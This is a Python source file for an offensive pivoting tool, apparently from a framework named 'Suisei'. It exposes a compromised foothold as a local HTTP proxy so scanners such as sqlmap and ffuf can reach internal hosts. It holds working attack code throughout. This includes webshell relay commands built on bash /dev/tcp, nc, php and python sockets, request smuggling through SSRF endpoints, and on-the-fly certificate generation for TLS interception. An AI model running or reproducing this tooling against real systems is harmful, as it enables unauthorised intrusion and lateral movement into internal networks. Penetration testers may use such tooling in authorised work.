#!/usr/bin/env python3
"""Local HTTP(S) proxy wrapper for pivot/foothold channels inside Suisei.

Bridges restricted jump-host capabilities into a standard local HTTP/HTTPS proxy
(`http://127.0.0.1:<port>`) so local web tools (`curl`, `ffuf`, `sqlmap`,
`requests`, `httpx`) can scan internal targets even when the jump host lacks tools.

Backends:
  - `socks5`: Wraps an upstream SOCKS5 tunnel (`ssh -D`, `chisel`, `reGeorg`, etc.)
    into an HTTP forward proxy + HTTPS `CONNECT` tunnel.
  - `rce-http`: Relays raw HTTP/1.1 requests over an HTTP RCE/webshell endpoint
    using minimal target primitives (`bash` `/dev/tcp`, `nc`, `php`, or `python`).
  - `ssrf`: Translates proxy requests into calls against an SSRF/fetch endpoint.
  - `cmd`: Delegates each request to a custom local bridge command via JSON stdin.
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import re
import select
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Callable


HOP_BY_HOP_HEADERS = frozenset({
    "connection",
    "keep-alive",
    "proxy-authenticate",
    "proxy-authorization",
    "proxy-connection",
    "te",
    "trailers",
    "transfer-encoding",
    "upgrade",
})


class NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def _build_opener(allow_redirects: bool = False) -> urllib.request.OpenerDirector:
    handlers: list[Any] = [urllib.request.ProxyHandler({})]
    if not allow_redirects:
        handlers.append(NoRedirectHandler())
    return urllib.request.build_opener(*handlers)


class EphemeralTlsMitm:
    """On-demand self-signed leaf cert generator (requires `openssl` CLI)."""

    def __init__(self) -> None:
        self._tmpdir = Path(tempfile.mkdtemp(prefix="pivot_mitm_"))
        self._lock = threading.Lock()
        self._cache: dict[str, ssl.SSLContext] = {}

    def close(self) -> None:
        shutil.rmtree(self._tmpdir, ignore_errors=True)

    def context_for(self, host: str) -> ssl.SSLContext:
        clean = re.sub(r"[^A-Za-z0-9._-]", "_", host) or "localhost"
        with self._lock:
            cached = self._cache.get(clean)
            if cached is not None:
                return cached
            key_path = self._tmpdir / f"{clean}.key"
            crt_path = self._tmpdir / f"{clean}.crt"
            is_ip = False
            try:
                socket.inet_aton(host)
                is_ip = True
            except OSError:
                is_ip = ":" in host
            san = f"IP:{host}" if is_ip else f"DNS:{host}"
            cmd = [
                "openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                "-keyout", str(key_path), "-out", str(crt_path),
                "-days", "2", "-subj", f"/CN={clean}",
                "-addext", f"subjectAltName={san}",
            ]
            subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(certfile=str(crt_path), keyfile=str(key_path))
            self._cache[clean] = ctx
            return ctx


def _parse_host_port(target: str, default_port: int) -> tuple[str, int]:
    target = target.strip()
    if target.startswith("["):
        end = target.find("]")
        if end != -1:
            host = target[1:end]
            rest = target[end + 1 :]
            if rest.startswith(":"):
                return host, int(rest[1:])
            return host, default_port
    if ":" in target:
        host, port_str = target.rsplit(":", 1)
        if port_str.isdigit():
            return host, int(port_str)
    return target, default_port


def _parse_kv_list(items: list[str]) -> dict[str, str]:
    parsed: dict[str, str] = {}
    for item in items:
        if ":" in item:
            k, v = item.split(":", 1)
        elif "=" in item:
            k, v = item.split("=", 1)
        else:
            raise ValueError(f"Expected Key:Value or Key=Value, got: {item}")
        parsed[k.strip()] = v.strip()
    return parsed


def _build_raw_http_request(
    method: str,
    path_and_query: str,
    host_header: str,
    headers: list[tuple[str, str]],
    body: bytes,
) -> bytes:
    lines = [f"{method} {path_and_query} HTTP/1.1"]
    has_host = False
    has_len = False
    for name, val in headers:
        low = name.lower()
        if low in HOP_BY_HOP_HEADERS:
            continue
        if low == "host":
            has_host = True
        if low == "content-length":
            has_len = True
        lines.append(f"{name}: {val}")
    if not has_host:
        lines.append(f"Host: {host_header}")
    if body and not has_len:
        lines.append(f"Content-Length: {len(body)}")
    lines.append("Connection: close")
    head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1")
    return head + body


def _read_http_message_from_sock(sock: socket.socket) -> bytes:
    """Read a complete HTTP response (status + headers + body) from `sock`."""
    buf = bytearray()
    while b"\r\n\r\n" not in buf and b"\n\n" not in buf:
        chunk = sock.recv(65536)
        if not chunk:
            return bytes(buf)
        buf.extend(chunk)
        if len(buf) > 1024 * 1024:
            break
    sep = b"\r\n\r\n" if b"\r\n\r\n" in buf else b"\n\n"
    idx = buf.find(sep)
    if idx == -1:
        return bytes(buf)
    header_end = idx + len(sep)
    header_text = bytes(buf[:idx]).decode("latin-1", errors="replace")
    lower_headers = header_text.lower()

    if "transfer-encoding: chunked" in lower_headers:
        while not _chunked_complete(bytes(buf[header_end:])):
            chunk = sock.recv(65536)
            if not chunk:
                break
            buf.extend(chunk)
        return bytes(buf)

    m = re.search(r"(?im)^content-length:\s*(\d+)\s*$", header_text)
    if m:
        content_len = int(m.group(1))
        while len(buf) - header_end < content_len:
            chunk = sock.recv(65536)
            if not chunk:
                break
            buf.extend(chunk)
        return bytes(buf[: header_end + content_len])

    # Fallback: read until remote closes (with socket timeout guard).
    while True:
        chunk = sock.recv(65536)
        if not chunk:
            break
        buf.extend(chunk)
    return bytes(buf)


def _chunked_complete(data: bytes) -> bool:
    pos = 0
    n = len(data)
    while True:
        crlf = data.find(b"\r\n", pos)
        if crlf == -1:
            return False
        size_line = data[pos:crlf].split(b";", 1)[0].strip()
        try:
            size = int(size_line, 16)
        except ValueError:
            return True
        pos = crlf + 2
        if size == 0:
            return pos + 2 <= n
        if pos + size + 2 > n:
            return False
        pos += size + 2


def _decode_chunked(data: bytes) -> bytes:
    out = bytearray()
    pos = 0
    while True:
        crlf = data.find(b"\r\n", pos)
        if crlf == -1:
            break
        size_line = data[pos:crlf].split(b";", 1)[0].strip()
        try:
            size = int(size_line, 16)
        except ValueError:
            break
        pos = crlf + 2
        if size == 0:
            break
        out.extend(data[pos : pos + size])
        pos += size + 2
    return bytes(out)


def _parse_raw_http_response(raw: bytes) -> tuple[int, str, list[tuple[str, str]], bytes]:
    sep = b"\r\n\r\n" if b"\r\n\r\n" in raw else (b"\n\n" if b"\n\n" in raw else None)
    if sep is None:
        return 502, "Bad Gateway", [("Content-Type", "text/plain")], raw
    head_bytes, body = raw.split(sep, 1)
    lines = head_bytes.decode("latin-1", errors="replace").splitlines()
    if not lines:
        return 502, "Bad Gateway", [], body
    status_line = lines[0]
    m = re.match(r"HTTP/\d(?:\.\d)?\s+(\d{3})(?:\s+(.*))?", status_line)
    status = int(m.group(1)) if m else 200
    reason = (m.group(2) or "OK").strip() if m else "OK"
    headers: list[tuple[str, str]] = []
    is_chunked = False
    for line in lines[1:]:
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        kl = k.strip().lower()
        vl = v.strip()
        if kl == "transfer-encoding" and "chunked" in vl.lower():
            is_chunked = True
            continue
        if kl in HOP_BY_HOP_HEADERS:
            continue
        headers.append((k.strip(), vl))
    if is_chunked:
        body = _decode_chunked(body)
        headers = [(k, v) for (k, v) in headers if k.lower() != "content-length"]
        headers.append(("Content-Length", str(len(body))))
    return status, reason, headers, body


def _socks5_connect(
    socks_host: str,
    socks_port: int,
    dst_host: str,
    dst_port: int,
    timeout: float,
    username: str | None = None,
    password: str | None = None,
) -> socket.socket:
    sock = socket.create_connection((socks_host, socks_port), timeout=timeout)
    sock.settimeout(timeout)
    try:
        if username is not None and password is not None:
            sock.sendall(b"\x05\x02\x00\x02")
        else:
            sock.sendall(b"\x05\x01\x00")
        greeting = sock.recv(2)
        if len(greeting) != 2 or greeting[0] != 0x05:
            raise OSError(f"Invalid SOCKS5 greeting: {greeting!r}")
        method = greeting[1]
        if method == 0x02:
            if username is None or password is None:
                raise OSError("SOCKS5 requires username/password")
            ub = username.encode("utf-8")
            pb = password.encode("utf-8")
            sock.sendall(bytes([0x01, len(ub)]) + ub + bytes([len(pb)]) + pb)
            auth_resp = sock.recv(2)
            if len(auth_resp) != 2 or auth_resp[1] != 0x00:
                raise OSError(f"SOCKS5 auth rejected: {auth_resp!r}")
        elif method != 0x00:
            raise OSError(f"SOCKS5 unsupported auth method: {method}")

        try:
            ipv4 = socket.inet_aton(dst_host)
            addr_part = b"\x01" + ipv4
        except OSError:
            hb = dst_host.encode("idna")
            addr_part = b"\x03" + bytes([len(hb)]) + hb

        req = b"\x05\x01\x00" + addr_part + dst_port.to_bytes(2, "big")
        sock.sendall(req)
        resp = sock.recv(4)
        if len(resp) < 4 or resp[1] != 0x00:
            rep = resp[1] if len(resp) >= 2 else -1
            raise OSError(f"SOCKS5 CONNECT failed with code {rep}")
        atyp = resp[3]
        if atyp == 0x01:
            sock.recv(6)
        elif atyp == 0x03:
            ln = sock.recv(1)[0]
            sock.recv(ln + 2)
        elif atyp == 0x04:
            sock.recv(18)
        return sock
    except Exception:
        sock.close()
        raise


def _pump_bidirectional(a: socket.socket, b: socket.socket, idle_timeout: float = 30.0) -> None:
    a.settimeout(None)
    b.settimeout(None)
    sockets = [a, b]
    try:
        while True:
            readable, _, exceptional = select.select(sockets, [], sockets, idle_timeout)
            if exceptional or not readable:
                break
            for s in readable:
                other = b if s is a else a
                data = s.recv(65536)
                if not data:
                    return
                other.sendall(data)
    except OSError:
        pass


def _build_rce_relay_command(
    engine: str,
    host: str,
    port: int,
    raw_req: bytes,
    timeout_sec: int,
) -> str:
    b64_req = base64.b64encode(raw_req).decode("ascii")
    # Strict validation to prevent shell metacharacter issues in host/port.
    if not re.fullmatch(r"[A-Za-z0-9._:-]+", host):
        raise ValueError(f"Unsafe target host: {host!r}")
    if not (1 <= port <= 65535):
        raise ValueError(f"Invalid target port: {port}")

    if engine == "bash":
        return (
            f"bash -c 'exec 3<>/dev/tcp/{host}/{port} && "
            f"printf \"%s\" \"{b64_req}\" | base64 -d >&3 && "
            f"cat <&3 | base64'"
        )
    if engine == "nc":
        return (
            f"sh -c 'printf \"%s\" \"{b64_req}\" | base64 -d | "
            f"nc -w {timeout_sec} {host} {port} | base64'"
        )
    if engine == "php":
        php_code = (
            f"$s=@stream_socket_client('tcp://{host}:{port}',$e,$es,{timeout_sec});"
            f"if(!$s){{fwrite(STDERR,$es);exit(1);}}"
            f"stream_set_timeout($s,{timeout_sec});"
            f"fwrite($s,base64_decode('{b64_req}'));"
            f"@stream_socket_shutdown($s,STREAM_SHUT_WR);"
            f"echo base64_encode(stream_get_contents($s));"
        )
        return f"php -r {json.dumps(php_code)}"
    if engine == "python":
        py_code = (
            "import base64,socket;"
            f"s=socket.create_connection(({host!r},{port}),timeout={timeout_sec});"
            f"s.sendall(base64.b64decode({b64_req!r}));"
            "s.shutdown(socket.SHUT_WR);"
            "chunks=[];"
            "\nwhile True:\n d=s.recv(65536)\n if not d: break\n chunks.append(d)\n"
            "print(base64.b64encode(b''.join(chunks)).decode())"
        )
        return f"python3 -c {json.dumps(py_code)}"
    raise ValueError(f"Unsupported target engine: {engine}")


def _extract_payload(
    raw_body: bytes,
    extract_json_key: str | None,
    extract_regex: str | None,
) -> tuple[int | None, dict[str, str] | None, bytes]:
    text = raw_body.decode("utf-8", errors="replace")
    if extract_json_key:
        try:
            obj = json.loads(text)
            cur: Any = obj
            for part in extract_json_key.split("."):
                if isinstance(cur, dict):
                    cur = cur.get(part)
                else:
                    cur = None
                    break
            if isinstance(cur, str):
                return (
                    obj.get("status") if isinstance(obj, dict) and isinstance(obj.get("status"), int) else None,
                    obj.get("headers") if isinstance(obj, dict) and isinstance(obj.get("headers"), dict) else None,
                    cur.encode("utf-8"),
                )
        except Exception:
            pass
    if extract_regex:
        m = re.search(extract_regex, text, flags=re.DOTALL)
        if m:
            extracted = m.group(1) if m.lastindex else m.group(0)
            return None, None, extracted.encode("utf-8", errors="replace")
    return None, None, raw_body


class RateLimiter:
    def __init__(self, rps: float) -> None:
        self._min_interval = (1.0 / rps) if rps > 0 else 0.0
        self._lock = threading.Lock()
        self._next_at = 0.0

    def wait(self) -> None:
        if self._min_interval <= 0:
            return
        with self._lock:
            now = time.monotonic()
            delay = max(0.0, self._next_at - now)
            self._next_at = max(now, self._next_at) + self._min_interval
        if delay > 0:
            time.sleep(delay)


class PivotServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, server_address: tuple[str, int], handler_cls: type[BaseHTTPRequestHandler], args: argparse.Namespace) -> None:
        self.args = args
        self.rate_limiter = RateLimiter(args.rps)
        self.mitm = EphemeralTlsMitm() if args.tls_mitm else None
        super().__init__(server_address, handler_cls)

    def server_close(self) -> None:
        if self.mitm is not None:
            self.mitm.close()
        super().server_close()


class PivotProxyHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, format: str, *args: Any) -> None:
        if self.server.args.verbose:  # type: ignore[attr-defined]
            sys.stderr.write(f"[pivot-proxy] {self.address_string()} - {format % args}\n")

    def _send_error_text(self, code: int, msg: str) -> None:
        body = (msg + "\n").encode("utf-8", errors="replace")
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _send_http_tuple(
        self,
        status: int,
        reason: str,
        headers: list[tuple[str, str]],
        body: bytes,
    ) -> None:
        self.send_response(status, reason)
        for k, v in headers:
            if k.lower() in HOP_BY_HOP_HEADERS or k.lower() == "content-length":
                continue
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        if self.command != "HEAD" and body:
            self.wfile.write(body)

    def _read_request_body(self) -> bytes:
        cl = self.headers.get("Content-Length")
        if cl and cl.isdigit():
            return self.rfile.read(int(cl))
        return b""

    def do_CONNECT(self) -> None:  # noqa: N802
        server: PivotServer = self.server  # type: ignore[assignment]
        args = server.args
        host, port = _parse_host_port(self.path, 443)

        if args.mode == "socks5":
            socks_host, socks_port = _parse_host_port(args.upstream, 1080)
            try:
                upstream = _socks5_connect(
                    socks_host,
                    socks_port,
                    host,
                    port,
                    args.timeout,
                    args.socks_user,
                    args.socks_pass,
                )
            except Exception as exc:
                self._send_error_text(502, f"SOCKS5 CONNECT error: {exc}")
                return
            self.send_response(200, "Connection Established")
            self.end_headers()
            _pump_bidirectional(self.connection, upstream)
            upstream.close()
            return

        if server.mitm is not None:
            try:
                ctx = server.mitm.context_for(host)
            except Exception as exc:
                self._send_error_text(502, f"TLS MITM cert error: {exc}")
                return
            self.send_response(200, "Connection Established")
            self.end_headers()
            tls_sock = ctx.wrap_socket(self.connection, server_side=True)
            try:
                self._handle_mitm_https(tls_sock, host, port)
            finally:
                try:
                    tls_sock.close()
                except OSError:
                    pass
            return

        self._send_error_text(
            501,
            "CONNECT tunnel is unsupported in this mode without --tls-mitm (or use plain http:// URL).",
        )

    def _handle_mitm_https(self, tls_sock: ssl.SSLSocket, host: str, port: int) -> None:
        rfile = tls_sock.makefile("rb")
        try:
            req_line = rfile.readline(65536).decode("latin-1", errors="replace").strip()
            if not req_line:
                return
            parts = req_line.split(" ", 2)
            if len(parts) < 2:
                return
            method, target_path = parts[0], parts[1]
            hdrs: list[tuple[str, str]] = []
            content_len = 0
            while True:
                line = rfile.readline(65536).decode("latin-1", errors="replace")
                if not line or line in ("\r\n", "\n"):
                    break
                if ":" in line:
                    k, v = line.split(":", 1)
                    ks, vs = k.strip(), v.strip()
                    hdrs.append((ks, vs))
                    if ks.lower() == "content-length" and vs.isdigit():
                        content_len = int(vs)
            body = rfile.read(content_len) if content_len > 0 else b""
            url = f"https://{host}{'' if port == 443 else f':{port}'}{target_path}"
            status, reason, resp_headers, resp_body = self._dispatch_request(
                method=method,
                url=url,
                host=host,
                port=port,
                tls=True,
                path_and_query=target_path,
                headers=hdrs,
                body=body,
            )
            out = [f"HTTP/1.1 {status} {reason}"]
            for k, v in resp_headers:
                if k.lower() in HOP_BY_HOP_HEADERS or k.lower() == "content-length":
                    continue
                out.append(f"{k}: {v}")
            out.append(f"Content-Length: {len(resp_body)}")
            out.append("Connection: close")
            tls_sock.sendall(("\r\n".join(out) + "\r\n\r\n").encode("latin-1"))
            if method != "HEAD" and resp_body:
                tls_sock.sendall(resp_body)
        except Exception as exc:
            err = f"MITM dispatch error: {exc}\n".encode("utf-8")
            try:
                tls_sock.sendall(
                    f"HTTP/1.1 502 Bad Gateway\r\nContent-Length: {len(err)}\r\nConnection: close\r\n\r\n".encode("latin-1")
                    + err
                )
            except OSError:
                pass
        finally:
            rfile.close()

    def _handle_forward(self) -> None:
        parsed = urllib.parse.urlsplit(self.path)
        if parsed.scheme in ("http", "https") and parsed.netloc:
            default_port = 443 if parsed.scheme == "https" else 80
            host, port = _parse_host_port(parsed.netloc, default_port)
            tls = parsed.scheme == "https"
            path_and_query = (parsed.path or "/") + (f"?{parsed.query}" if parsed.query else "")
            url = self.path
        else:
            host_hdr = self.headers.get("Host", "")
            if not host_hdr:
                self._send_error_text(400, "Missing target URL or Host header")
                return
            host, port = _parse_host_port(host_hdr, 80)
            tls = False
            path_and_query = self.path
            url = f"http://{host_hdr}{path_and_query}"

        body = self._read_request_body()
        headers = [(k, v) for (k, v) in self.headers.items()]
        try:
            status, reason, resp_headers, resp_body = self._dispatch_request(
                method=self.command,
                url=url,
                host=host,
                port=port,
                tls=tls,
                path_and_query=path_and_query,
                headers=headers,
                body=body,
            )
            self._send_http_tuple(status, reason, resp_headers, resp_body)
        except Exception as exc:
            self._send_error_text(502, f"Pivot backend error: {exc}")

    do_GET = _handle_forward
    do_POST = _handle_forward
    do_PUT = _handle_forward
    do_DELETE = _handle_forward
    do_PATCH = _handle_forward
    do_HEAD = _handle_forward
    do_OPTIONS = _handle_forward

    def _dispatch_request(
        self,
        *,
        method: str,
        url: str,
        host: str,
        port: int,
        tls: bool,
        path_and_query: str,
        headers: list[tuple[str, str]],
        body: bytes,
    ) -> tuple[int, str, list[tuple[str, str]], bytes]:
        server: PivotServer = self.server  # type: ignore[assignment]
        args = server.args
        server.rate_limiter.wait()

        if args.mode == "socks5":
            socks_host, socks_port = _parse_host_port(args.upstream, 1080)
            raw_req = _build_raw_http_request(method, path_and_query, f"{host}:{port}", headers, body)
            sock = _socks5_connect(
                socks_host,
                socks_port,
                host,
                port,
                args.timeout,
                args.socks_user,
                args.socks_pass,
            )
            try:
                if tls:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    sock = ctx.wrap_socket(sock, server_hostname=host)
                sock.sendall(raw_req)
                raw_resp = _read_http_message_from_sock(sock)
            finally:
                sock.close()
            return _parse_raw_http_response(raw_resp)

        if args.mode == "ssrf":
            return self._dispatch_ssrf(url)

        if args.mode == "rce-http":
            raw_req = _build_raw_http_request(method, path_and_query, f"{host}:{port}", headers, body)
            return self._dispatch_rce_http(host, port, raw_req)

        if args.mode == "cmd":
            raw_req = _build_raw_http_request(method, path_and_query, f"{host}:{port}", headers, body)
            return self._dispatch_cmd_bridge(
                method=method,
                url=url,
                host=host,
                port=port,
                tls=tls,
                path_and_query=path_and_query,
                headers=headers,
                body=body,
                raw_req=raw_req,
            )

        raise ValueError(f"Unsupported mode: {args.mode}")

    def _dispatch_ssrf(self, target_url: str) -> tuple[int, str, list[tuple[str, str]], bytes]:
        args = self.server.args  # type: ignore[attr-defined]
        opener = _build_opener(allow_redirects=False)
        ssrf_headers = _parse_kv_list(args.header)
        method = args.ssrf_method.upper()
        req_url = args.ssrf_url
        data: bytes | None = None

        if "{URL}" in req_url:
            req_url = req_url.replace("{URL}", urllib.parse.quote(target_url, safe=""))
        if args.ssrf_json:
            payload = args.ssrf_json.replace("{URL}", target_url)
            data = payload.encode("utf-8")
            ssrf_headers.setdefault("Content-Type", "application/json")
            if method == "GET":
                method = "POST"
        elif args.url_param:
            if method == "GET":
                sep = "&" if "?" in req_url else "?"
                req_url = f"{req_url}{sep}{urllib.parse.urlencode({args.url_param: target_url})}"
            else:
                data = urllib.parse.urlencode({args.url_param: target_url}).encode("utf-8")
                ssrf_headers.setdefault("Content-Type", "application/x-www-form-urlencoded")

        req = urllib.request.Request(req_url, data=data, headers=ssrf_headers, method=method)
        try:
            with opener.open(req, timeout=args.timeout) as resp:
                status = getattr(resp, "status", 200)
                resp_headers = [(k, v) for k, v in resp.headers.items()]
                raw_body = resp.read()
        except urllib.error.HTTPError as err:
            status = err.code
            resp_headers = [(k, v) for k, v in (err.headers.items() if err.headers else [])]
            raw_body = err.read()

        ext_status, ext_headers, ext_body = _extract_payload(
            raw_body, args.extract_json_key, args.extract_regex
        )
        if ext_status is not None:
            status = ext_status
        if ext_headers is not None:
            resp_headers = [(str(k), str(v)) for k, v in ext_headers.items()]
        return status, "OK", resp_headers, ext_body

    def _dispatch_rce_http(
        self,
        host: str,
        port: int,
        raw_req: bytes,
    ) -> tuple[int, str, list[tuple[str, str]], bytes]:
        args = self.server.args  # type: ignore[attr-defined]
        cmd = _build_rce_relay_command(
            args.target_engine, host, port, raw_req, max(2, int(args.timeout))
        )
        opener = _build_opener(allow_redirects=False)
        rce_headers = _parse_kv_list(args.header)
        method = args.rce_method.upper()
        req_url = args.rce_url
        data: bytes | None = None

        if "{CMD}" in req_url:
            req_url = req_url.replace("{CMD}", urllib.parse.quote(cmd, safe=""))
        if args.rce_json:
            escaped_cmd = json.dumps(cmd)[1:-1]
            data = args.rce_json.replace("{CMD}", escaped_cmd).encode("utf-8")
            rce_headers.setdefault("Content-Type", "application/json")
            if method == "GET":
                method = "POST"
        elif args.rce_param:
            if method == "GET":
                sep = "&" if "?" in req_url else "?"
                req_url = f"{req_url}{sep}{urllib.parse.urlencode({args.rce_param: cmd})}"
            else:
                data = urllib.parse.urlencode({args.rce_param: cmd}).encode("utf-8")
                rce_headers.setdefault("Content-Type", "application/x-www-form-urlencoded")

        req = urllib.request.Request(req_url, data=data, headers=rce_headers, method=method)
        try:
            with opener.open(req, timeout=args.timeout + 3) as resp:
                raw_body = resp.read()
        except urllib.error.HTTPError as err:
            raw_body = err.read()

        _, _, extracted = _extract_payload(raw_body, args.extract_json_key, args.extract_regex)
        b64_clean = re.sub(rb"[^A-Za-z0-9+/=]", b"", extracted)
        if not b64_clean:
            return 502, "Bad Gateway", [("Content-Type", "text/plain")], raw_body
        try:
            decoded_http = base64.b64decode(b64_clean, validate=False)
        except Exception as exc:
            return 502, "Bad Gateway", [("Content-Type", "text/plain")], f"base64 decode error: {exc}\n".encode()
        return _parse_raw_http_response(decoded_http)

    def _dispatch_cmd_bridge(
        self,
        *,
        method: str,
        url: str,
        host: str,
        port: int,
        tls: bool,
        path_and_query: str,
        headers: list[tuple[str, str]],
        body: bytes,
        raw_req: bytes,
    ) -> tuple[int, str, list[tuple[str, str]], bytes]:
        args = self.server.args  # type: ignore[attr-defined]
        payload = json.dumps({
            "method": method,
            "url": url,
            "host": host,
            "port": port,
            "tls": tls,
            "path": path_and_query,
            "headers": {k: v for k, v in headers},
            "body_b64": base64.b64encode(body).decode("ascii"),
            "raw_request_b64": base64.b64encode(raw_req).decode("ascii"),
        }).encode("utf-8")
        proc = subprocess.run(
            args.bridge_cmd,
            shell=True,
            input=payload,
            capture_output=True,
            timeout=args.timeout + 5,
        )
        if proc.returncode != 0 and not proc.stdout:
            err = proc.stderr.decode("utf-8", errors="replace") or f"bridge exited {proc.returncode}"
            return 502, "Bad Gateway", [("Content-Type", "text/plain")], err.encode("utf-8")
        out = proc.stdout
        if out.lstrip().startswith(b"{"):
            try:
                obj = json.loads(out.decode("utf-8"))
                if "raw_response_b64" in obj:
                    return _parse_raw_http_response(base64.b64decode(obj["raw_response_b64"]))
                if "status" in obj:
                    resp_body = (
                        base64.b64decode(obj["body_b64"])
                        if "body_b64" in obj
                        else str(obj.get("body", "")).encode("utf-8")
                    )
                    resp_hdrs = [(str(k), str(v)) for k, v in (obj.get("headers") or {}).items()]
                    return int(obj["status"]), str(obj.get("reason", "OK")), resp_hdrs, resp_body
            except Exception:
                pass
        return _parse_raw_http_response(out)


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Expose a pivot channel as a local HTTP(S) proxy.")
    p.add_argument("--mode", required=True, choices=["socks5", "rce-http", "ssrf", "cmd"])
    p.add_argument("--listen", default="127.0.0.1:18080", help="Local bind host:port (default 127.0.0.1:18080)")
    p.add_argument("--timeout", type=float, default=10.0, help="Backend request timeout in seconds")
    p.add_argument("--rps", type=float, default=0.0, help="Global max requests/sec across pivot (0=unlimited)")
    p.add_argument("--tls-mitm", action="store_true", help="Terminate CONNECT TLS locally (for ssrf/rce-http/cmd)")
    p.add_argument("--header", action="append", default=[], help="Extra header for upstream HTTP call (Key: Value)")
    p.add_argument("--extract-json-key", default=None, help="Dot path to response string inside JSON wrapper")
    p.add_argument("--extract-regex", default=None, help="Regex (capture group 1) to unwrap response text")
    p.add_argument("--verbose", action="store_true")

    # socks5
    p.add_argument("--upstream", default="127.0.0.1:1080", help="Upstream SOCKS5 host:port")
    p.add_argument("--socks-user", default=None)
    p.add_argument("--socks-pass", default=None)

    # rce-http
    p.add_argument("--rce-url", default="", help="HTTP RCE endpoint URL (supports {CMD} placeholder)")
    p.add_argument("--rce-method", default="POST")
    p.add_argument("--rce-param", default="cmd", help="Query/Form parameter name for command")
    p.add_argument("--rce-json", default=None, help="JSON body template containing {CMD}")
    p.add_argument("--target-engine", default="bash", choices=["bash", "nc", "php", "python"])

    # ssrf
    p.add_argument("--ssrf-url", default="", help="SSRF endpoint URL (supports {URL} placeholder)")
    p.add_argument("--ssrf-method", default="GET")
    p.add_argument("--url-param", default="url", help="Query/Form parameter name for target URL")
    p.add_argument("--ssrf-json", default=None, help="JSON body template containing {URL}")

    # cmd
    p.add_argument("--bridge-cmd", default="", help="Local command reading request JSON on stdin")
    return p.parse_args(argv)


def main() -> int:
    args = parse_args()
    if args.mode == "rce-http" and not args.rce_url:
        sys.stderr.write("--rce-url is required for --mode rce-http\n")
        return 2
    if args.mode == "ssrf" and not args.ssrf_url:
        sys.stderr.write("--ssrf-url is required for --mode ssrf\n")
        return 2
    if args.mode == "cmd" and not args.bridge_cmd:
        sys.stderr.write("--bridge-cmd is required for --mode cmd\n")
        return 2

    bind_host, bind_port = _parse_host_port(args.listen, 18080)
    server = PivotServer((bind_host, bind_port), PivotProxyHandler, args)
    actual_host, actual_port = server.server_address[:2]
    print(
        f"[pivot-proxy] listening on http://{actual_host}:{actual_port} "
        f"(mode={args.mode}, rps={args.rps or 'unlimited'}, tls_mitm={args.tls_mitm})",
        flush=True,
    )
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
